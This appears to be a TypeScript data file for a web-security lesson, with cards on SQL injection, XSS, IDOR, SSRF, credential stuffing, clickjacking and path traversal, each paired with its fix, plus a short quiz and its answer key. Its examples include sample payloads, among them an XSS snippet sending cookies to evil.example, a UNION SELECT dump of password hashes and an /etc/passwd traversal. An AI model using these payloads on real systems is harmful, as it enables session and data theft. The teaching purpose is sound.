import type { Lesson } from '../lessonTypes'

const lesson: Lesson = {
  cards: [
    {
      title: 'One mistake behind most attacks',
      text: 'Most web attacks work because the app trusts what the user sends. It treats input as code, or as proof of who may see something. Every fix keeps input as plain data.',
      focus: ['Attacker', 'Web App'],
      remember: 'Input is data, never code, never proof.',
    },
    {
      title: 'SQL injection',
      text: 'The app pastes the search text into its SQL. A quote in the input closes the string, and the rest runs as SQL. The attacker can read any table.',
      focus: ['Input Validation', 'Database'],
      example: "input:  x' UNION SELECT id, email, password_hash FROM users --\nquery:  … WHERE name = 'x' UNION SELECT id, email, password_hash FROM users --'",
    },
    {
      title: 'Parameters stop it completely',
      text: 'With a placeholder, the SQL and the value travel separately. The database reads the SQL first, then fills in the value, so input can never change the query. Escaping quotes by hand is not enough.',
      focus: ['Parameterised Query', 'Database'],
      example: "pool.query('SELECT … WHERE name = $1', [q])  →  0 rows",
    },
    {
      title: 'XSS runs a script on your site',
      text: 'A review contains HTML with a hidden script. If the page shows it as HTML, every visitor\'s browser runs it. The script can steal their session or act as them.',
      focus: ['Attacker', 'Victim Browser'],
      example: 'Great! <img src=x onerror="fetch(\'https://evil.example/c?\'+document.cookie)">',
    },
    {
      title: 'Encode, add a CSP, hide the cookie',
      text: 'Show user text as text: < becomes &lt;. A Content-Security-Policy tells the browser to run only your own script files. An HttpOnly cookie cannot be read by any script.',
      focus: ['Output Encoding + CSP', 'Victim Browser'],
      example: "Content-Security-Policy: script-src 'self'\nSet-Cookie: session=…; HttpOnly; Secure; SameSite=Lax",
    },
    {
      title: 'IDOR: change the number, see the data',
      text: 'A signed-in customer opens order 1001, then types 1002. If the app never checks the owner, they see someone else\'s order. A script can walk every id.',
      focus: ['Access Check', 'Database'],
      example: 'WHERE id = $1 AND customer_id = $2   ← the owner comes from the session',
      remember: 'Random ids make guessing harder; only a check stops it.',
    },
    {
      title: 'SSRF: your server fetches for the attacker',
      text: 'The app fetches webhook URLs. The attacker gives 169.254.169.254, the cloud\'s metadata address. From inside, the server can reach it and leak its own cloud keys.',
      focus: ['URL Fetcher', 'Cloud Metadata Service'],
      remember: 'Allow only public https addresses, and follow no redirects.',
    },
    {
      title: 'Credential stuffing beats simple limits',
      text: 'Attackers try passwords leaked from other sites, one try per account, from many addresses. Lockouts and per-address limits never trigger. A second factor and alerts on the total do.',
      focus: ['Rate Limiter', 'Security Logs'],
      example: '10k pairs ÷ 500 addresses = 20 tries each\n1 in 200 still work (an example) = 50 accounts\nwith MFA: 0',
    },
    {
      title: 'Clickjacking and path traversal',
      text: 'Clickjacking hides your page in a frame under a fake button: one header stops it. Path traversal uses ../ to leave a folder: check the full path, or use ids instead of names.',
      focus: ['Output Encoding + CSP', 'File Store'],
      example: "Content-Security-Policy: frame-ancestors 'none'\n/invoices/../../etc/passwd → refused",
    },
    {
      title: 'A WAF is the second layer',
      text: 'A WAF at the edge blocks obvious payloads like \' OR \'1\'=\'1. It cannot see a missing owner check or the URL your server fetches later. Fix the code first.',
      focus: ['Edge + WAF', 'Web App'],
      remember: 'Code fixes stop attacks; the WAF catches some of what slips through.',
    },
  ],
  quiz: [
    {
      question: 'Which change stops SQL injection completely?',
      options: ['Removing quote characters from the input', 'Blocking the word SELECT', 'Sending the input as a query parameter', 'Turning on a WAF'],
      answer: 2,
      why: 'A parameter travels separately from the SQL, so it can only ever be a value. Filters and WAF rules can be dodged with other encodings.',
    },
    {
      question: 'A signed-in user changes /api/orders/1001 to /api/orders/1002 and sees another customer\'s order. What fixes it?',
      options: ['Switch ids to UUIDs', 'Add the owner from the session to the query: WHERE id = $1 AND customer_id = $2', 'Put the API behind a WAF', 'Hide the order link in the UI'],
      answer: 1,
      why: 'Only an ownership check removes the hole. UUIDs are hard to guess but still leak, and a WAF sees a normal request.',
    },
    {
      question: 'Why does a WAF not stop SSRF?',
      options: ['SSRF only uses UDP', 'The dangerous request is the one your server makes, which the WAF never sees', 'WAFs only work on GET requests', 'SSRF payloads are always encrypted'],
      answer: 1,
      why: 'The WAF only sees a form with a URL in it. The request to 169.254.169.254 leaves from your server later, so the check must be in the fetching code.',
    },
  ],
}

export default lesson
